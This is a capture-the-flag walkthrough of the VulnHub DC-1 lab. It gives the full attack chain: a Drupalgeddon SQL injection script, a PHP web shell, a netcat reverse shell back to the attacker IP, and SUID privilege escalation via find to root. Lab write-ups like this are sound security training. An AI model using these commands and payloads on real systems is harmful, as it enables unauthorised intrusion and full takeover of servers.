====================================================================
DC-1 VulnHub Machine - Complete Walkthrough & Exploitation Notes
====================================================================

--- [1. Target Overview] ---
* Target Name:  DC-1 (VulnHub)
* Target IP:    192.168.75.129
* OS:           Debian 7
* CMS:          Drupal 7.x
* Attacker IP:  192.168.75.128 (Kali Linux)

--- [2. The Flag Checklist] ---
* Flag 1: Web root directory (/var/www/flag1.txt)
* Flag 2: Drupal Configuration file (/var/www/sites/default/settings.php)
* Flag 3: MySQL Configuration area (/var/lib/mysql/debian-5.5.flag)
* Flag 4: User Home directory (/home/flag4/flag4.txt)
* Flag 5: The Final Flag (/root/thefinalflag.txt)

--- [3. Step-by-Step Exploitation Chain] ---

Step 1: Exploitation (CVE-2014-3704 "Drupalgeddon")
--------------------------------------------------
We leveraged an SQL Injection vulnerability in Drupal to inject an administrator 
user without logging in first.

Command:
python3 drupalgeddon.py -t http://192.168.75.129/ -u testadmin -p testpass

Step 2: Web Shell Execution
---------------------------
Logged into the admin panel, enabled the PHP Filter module, created a basic page,
and injected our web shell in the body:

<?php system($_GET['cmd']); ?>

Step 3: Interactive Reverse Shell
---------------------------------
We started a listener on our Kali machine:
nc -lvnp 4444

Then we ran the following payload in the browser using the "cmd" parameter:
nc -e /bin/bash 192.168.75.128 4444

Once connected, we upgraded to a stable PTY terminal:
python -c 'import pty; pty.spawn("/bin/bash")'

Step 4: SUID Privilege Escalation
---------------------------------
We audited SUID binaries on the target:
find / -perm -4000 -type f 2>/dev/null

We discovered /usr/bin/find was running with root permissions. We exploited 
this to escape to a root shell:
find / -type f -name flag4.txt -exec "/bin/sh" \;

This granted us UID 0 (root), allowing us to read the final flag file in the 
/root directory.

====================================================================
EOF - Lab Completed Successfully.
====================================================================
